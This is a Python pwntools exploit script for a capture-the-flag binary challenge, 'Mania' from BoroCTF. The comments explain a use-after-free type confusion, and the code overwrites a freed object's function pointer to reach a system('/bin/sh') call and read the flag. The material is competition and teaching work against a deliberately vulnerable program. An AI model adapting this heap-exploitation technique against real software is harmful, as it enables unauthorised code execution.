#!/usr/bin/env python3
# Mania (BoroCTF Pwn 200) - UAF type-confusion single-byte/3-byte overwrite.
#
# imaginaryFriend (packed): double rating(8) + title[32] + special_ability[32]  = 72B
# realPerson      (packed): firstName[32] + lastName[32] + void(*conversate)()  = 72B
# Same malloc size -> same tcache bin.
#
# Chain:
#   meet()  -> RF chunk allocated, conversate = realConversation (0x401717)
#   ghost() -> free(RF) back to tcache (offset 64 conversate bytes untouched)
#   imagine -> malloc reuses same chunk; special_ability (off 40..72) overlaps
#              conversate (off 64). special_ability[24..] == conversate bytes.
#              Write 0x401731 (idealConversation) there. fgets null-terminates
#              one byte past, so supply 3 bytes (31 17 40) -> off 67 nulled (ok).
#   interact -> RF->conversate() == idealConversation() -> system("/bin/sh").
from pwn import *

context.binary = exe = ELF("/work/handout/mania_extracted/chal", checksec=False)
context.log_level = "info"

IDEAL = exe.symbols["idealConversation"]   # 0x401731

def conn():
    if args.REMOTE:
        return remote("0agn86asl3d2.boroctf.com", 44996)
    return process([exe.path])

io = conn()

def menu(c): io.sendlineafter(b"> ", c)
def meet(f, l):
    menu(b"3"); io.sendlineafter(b"firstName: ", f); io.sendlineafter(b"lastName: ", l)
def ghost(): menu(b"4")
def imagine(t, a, r=b"1.0"):
    menu(b"1"); io.sendlineafter(b"title: ", t)
    io.sendlineafter(b"ability: ", a); io.sendlineafter(b"rating: ", r)
def interact(): menu(b"5")

meet(b"a", b"b")
ghost()
# 24 pad + low 3 bytes of idealConversation -> overwrites conversate ptr
imagine(b"title", b"A" * 24 + p16(IDEAL & 0xffff) + bytes([(IDEAL >> 16) & 0xff]))
interact()

io.sendline(b"cat /app/flag.txt; cat flag.txt")
io.interactive()
